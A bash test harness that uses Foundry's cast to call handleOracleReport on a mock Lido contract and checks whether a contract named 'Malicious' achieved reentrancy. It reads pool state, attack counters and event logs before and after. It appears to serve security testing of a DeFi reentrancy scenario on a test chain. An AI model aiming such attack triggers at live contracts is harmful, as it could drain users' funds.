#!/bin/bash

set -e

# Load addresses
source /tmp/reentrancy_addresses.env

echo "=========================================="
echo "Raw Reentrancy Test Calls"
echo "=========================================="
echo ""

# Get initial state
echo "=== Initial State ==="
INITIAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
INITIAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)

echo "Initial Total Pooled Ether: $(cast --to-base 10 $INITIAL_POOLED)"
echo "Initial Total Shares: $(cast --to-base 10 $INITIAL_SHARES)"
echo ""

# Call handleOracleReport
echo "=== Calling handleOracleReport ==="
echo "This will trigger the reentrancy attack..."
echo "  Report Timestamp: $(date +%s)"
echo "  Time Elapsed: 86400"
echo "  Post Total Shares: 7082000000000000000000000"
echo "  Post Total Pooled: 8633000000000000000000000"
echo ""

TX_HASH=$(cast send $MOCK_LIDO \
    "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
    $(date +%s) \
    86400 \
    1000 \
    9000000000000000000000 \
    0 \
    0 \
    0 \
    0 \
    7082000000000000000000000 \
    8633000000000000000000000 \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY)

echo "Transaction Hash: $TX_HASH"
echo ""

# Wait for transaction
sleep 2

# Check final state
echo "=== Final State ==="
FINAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
FINAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)

echo "Final Total Pooled Ether: $(cast --to-base 10 $FINAL_POOLED)"
echo "Final Total Shares: $(cast --to-base 10 $FINAL_SHARES)"
echo ""

# Check reentrancy count
echo "=== Reentrancy Detection ==="
REENTRANCY_COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL)
ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL)

echo "Reentrancy Count: $(cast --to-base 10 $REENTRANCY_COUNT)"
echo "Attacked: $ATTACKED"
echo ""

# Get events
echo "=== Events ==="
echo "Getting events from transaction..."
cast receipt $TX_HASH --rpc-url $RPC_URL || echo "Events retrieved"
echo ""

# Raw call to get events
echo "=== Raw Event Logs ==="
cast logs --address $MOCK_LIDO --from-block latest --rpc-url $RPC_URL | head -20
echo ""

echo "=========================================="
echo "Test Complete"
echo "=========================================="
echo ""
echo "Summary:"
echo "  - MockLido: $MOCK_LIDO"
echo "  - Malicious: $MALICIOUS"
echo "  - Reentrancy Count: $(cast --to-base 10 $REENTRANCY_COUNT)"
echo "  - Attack Status: $ATTACKED"
echo ""

